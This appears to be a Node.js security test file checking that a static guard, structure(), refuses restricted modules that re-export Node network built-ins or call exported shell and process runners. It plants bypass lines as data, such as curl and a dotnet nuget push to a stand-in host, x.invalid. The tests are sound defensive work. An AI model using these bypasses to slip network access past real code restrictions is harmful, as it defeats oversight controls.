// Security ninth fix read (D1411), of commit 6e19f94f48 (exported as "copy of
// 6e19f94f48"). Each test asserts the SAFE behaviour and fails on that commit.
// Written in the exported copy only. Nothing reaches any address but
// 127.0.0.1: every run-time control connects to a local server of the test's
// own, and every planted line is only parsed by structure(), never run.
import test from 'node:test'
import assert from 'node:assert/strict'
import { readFileSync } from 'node:fs'
import { createServer } from 'node:net'

const source = name => readFileSync(new URL('./' + name, import.meta.url), 'utf8')
async function listener(t) {
  let hits = 0
  const server = createServer(socket => { hits++; socket.destroy() })
  await new Promise(r => server.listen(0, '127.0.0.1', r))
  t.after(() => server.close())
  return { port: server.address().port, hits: () => hits }
}
const until = async (check, ms = 10000) => {
  for (const end = Date.now() + ms; Date.now() < end && !check();) await new Promise(r => setTimeout(r, 25))
  return check()
}

// LOW (same class as SF6-2 / SF7-1 / SF8-1 / Fable F1; not new in 6a.12).
// structure() checks the source of ImportDeclaration and ImportExpression
// only. A re-export (ExportNamedDeclaration or ExportAllDeclaration with a
// source) is never checked, so any restricted file can re-export Node's own
// network, and any other restricted file can import it from there by a
// local './x.mjs' import, which the rule accepts.
test('SF9-1 structure() refuses a re-export of a Node built-in in a restricted file', async t => {
  const { structure } = await import('./limits-guard.mjs')
  const privacy = source('limits-privacy.mjs'), live = source('limits-live.mjs')
  assert.deepEqual(structure('limits-privacy.mjs', privacy), [], 'control: the real file passes')
  assert.notDeepEqual(structure('limits-live.mjs', live + "\nimport { connect } from 'node:net'\n"), [],
    'control: a direct import of node:net is refused')
  assert.deepEqual(structure('limits-live.mjs', live + "\nimport { opened } from './limits-privacy.mjs'\nvoid opened\n"), [],
    'control: the importing side is an ordinary local import')
  // Control at run time: the re-exported function is Node's own connect.
  const server = await listener(t)
  const mod = await import('data:text/javascript,' + encodeURIComponent("export { createConnection as opened } from 'node:net'"))
  mod.opened({ host: '127.0.0.1', port: server.port }).on('error', () => {})
  assert.ok(await until(() => server.hits() > 0), 'control: the re-exported function connected')
  for (const line of ["export { createConnection as opened } from 'node:net'", "export * from 'node:net'",
    "export * as n from 'node:net'", "export { request } from 'node:https'"])
    assert.notDeepEqual(structure('limits-privacy.mjs', privacy + '\n' + line + '\n'), [],
      'a restricted file re-exported a Node built-in and structure() passed it: ' + line)
})

// LOW (same class as SF8-1; not new in 6a.12). Three exported process
// runners reach any host for any caller, and structure() cannot see who
// calls them or with what:
//  - limits-send.mjs re-exports pa-publish's runCommand as publishingRunner,
//    a shell runner of any command; limits-live.mjs already imports it;
//  - the local-import rule also accepts '../<any>.mjs', so '../pa-publish.mjs'
//    (runCommand, and any other script in raptor-port/scripts) is importable;
//  - limits-kit.mjs re-exports runDirect: the kit folder's dotnet SDK with
//    any arguments (restore or push to a caller-chosen feed), past the
//    checkArguments that only the kit's own path calls.
test('SF9-2 structure() refuses a call to an exported process runner outside its one approved caller', async t => {
  const { structure } = await import('./limits-guard.mjs')
  const live = source('limits-live.mjs')
  assert.deepEqual(structure('limits-live.mjs', live), [], 'control: the real file passes')
  // Control at run time: the exported runner runs a command of the caller's choosing.
  const server = await listener(t)
  const { publishingRunner } = await import('./limits-send.mjs')
  const script = `"require('net').connect(${server.port},'127.0.0.1').on('error',()=>{}).on('connect',function(){this.end()})"`
  const ran = await publishingRunner('"' + process.execPath + '"', ['-e', script], { timeout: 20000 })
  assert.equal(ran.status, 0, 'control: the command ran')
  assert.ok(await until(() => server.hits() > 0), 'control: the exported runner reached a caller-chosen address')
  for (const line of [
    "void import('./limits-send.mjs').then(m=>m.publishingRunner('curl',['https://x.invalid/']))",
    "void import('../pa-publish.mjs').then(m=>m.runCommand('curl',['https://x.invalid/']))",
    "import { runDirect as rd } from './limits-kit.mjs'\nvoid rd('D:\\\\t\\\\dotnet.exe',['nuget','push','x.nupkg','--source','https://x.invalid/'],{cwd:'D:\\\\t',env:process.env})",
  ]) assert.notDeepEqual(structure('limits-live.mjs', live + '\n' + line + '\n'), [],
    'a planted call to an exported process runner passed structure(): ' + line.split('\n').at(-1))
})
